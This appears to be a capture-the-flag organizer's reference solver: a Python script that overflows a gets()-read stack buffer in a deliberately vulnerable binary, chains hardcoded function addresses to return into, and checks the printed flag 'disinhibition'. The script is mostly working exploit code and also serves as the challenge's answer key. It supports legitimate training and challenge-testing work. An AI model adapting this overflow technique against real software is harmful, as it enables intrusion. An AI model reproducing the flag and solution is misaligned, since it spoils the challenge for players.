#!/usr/bin/env python3
"""
Reference solver for the "When Boundaries Break" downloadable pwn binary —
for the organizing team's own verification, NOT shipped to players.

Usage: python3 solve.py <path-to-compiled-binary>
(defaults to ./main in this directory if omitted)

How it works: main.c's blur() has a 16-byte stack buffer read with gets()
(no stack protector, no PIE), so the saved return address sits 24 bytes in.
Overwriting it with a chain of the story-word functions' addresses (each one
`ret`s into the next since none take arguments) makes the binary print one
flag letter per function, spelling the flag end to end. Each function now
prints its letter directly (no more ans.txt/setuid indirection — that was
only meaningful when the binary ran on a shared multi-user SSH box; once a
player owns the whole binary locally there's no privilege boundary left for
it to enforce).
"""
import struct
import subprocess
import sys

ADDRS = {
    "boundaries": 0x4011B6,
    "lines": 0x401204,
    "traces": 0x401252,
    "fractures": 0x4012A0,
    "memories": 0x4012EE,
    "waiting": 0x40133C,
    "touch": 0x40138A,
    "belong": 0x4013D8,
    "hidden": 0x401426,
    "things": 0x401474,
    "feel": 0x4014C2,
    "stay": 0x401510,
    "tell": 0x40155E,
}
ORDER = [
    "boundaries", "lines", "traces", "fractures", "memories", "waiting",
    "touch", "belong", "hidden", "things", "feel", "stay", "tell",
]
# Addresses above are from `nm main` against the image built by this repo's
# documented gcc flags (see docs/README.md). If you rebuild with a different
# toolchain/base image, re-run `nm main | grep -E " T (boundaries|lines|...)$"`
# first and update this dict — they're static because the binary is built
# -no-pie.

OFFSET = 24  # buffer[16] + saved rbp, empirically confirmed against this build


def build_payload() -> bytes:
    payload = b"A" * OFFSET
    payload += b"".join(struct.pack("<Q", ADDRS[name]) for name in ORDER)
    return payload + b"\n"


def main():
    binary = sys.argv[1] if len(sys.argv) > 1 else "./main"

    proc = subprocess.run(
        [binary],
        input=build_payload(),
        capture_output=True,
    )
    letters = [
        line.split(b": ")[1].decode()
        for line in proc.stdout.splitlines()
        if line.startswith(b"Letter: ")
    ]
    flag = "".join(letters)
    print("flag letters seen:", flag)
    assert flag == "disinhibition", f"unexpected flag output: {flag!r}"
    print("OK — matches the seeded flag.")


if __name__ == "__main__":
    main()
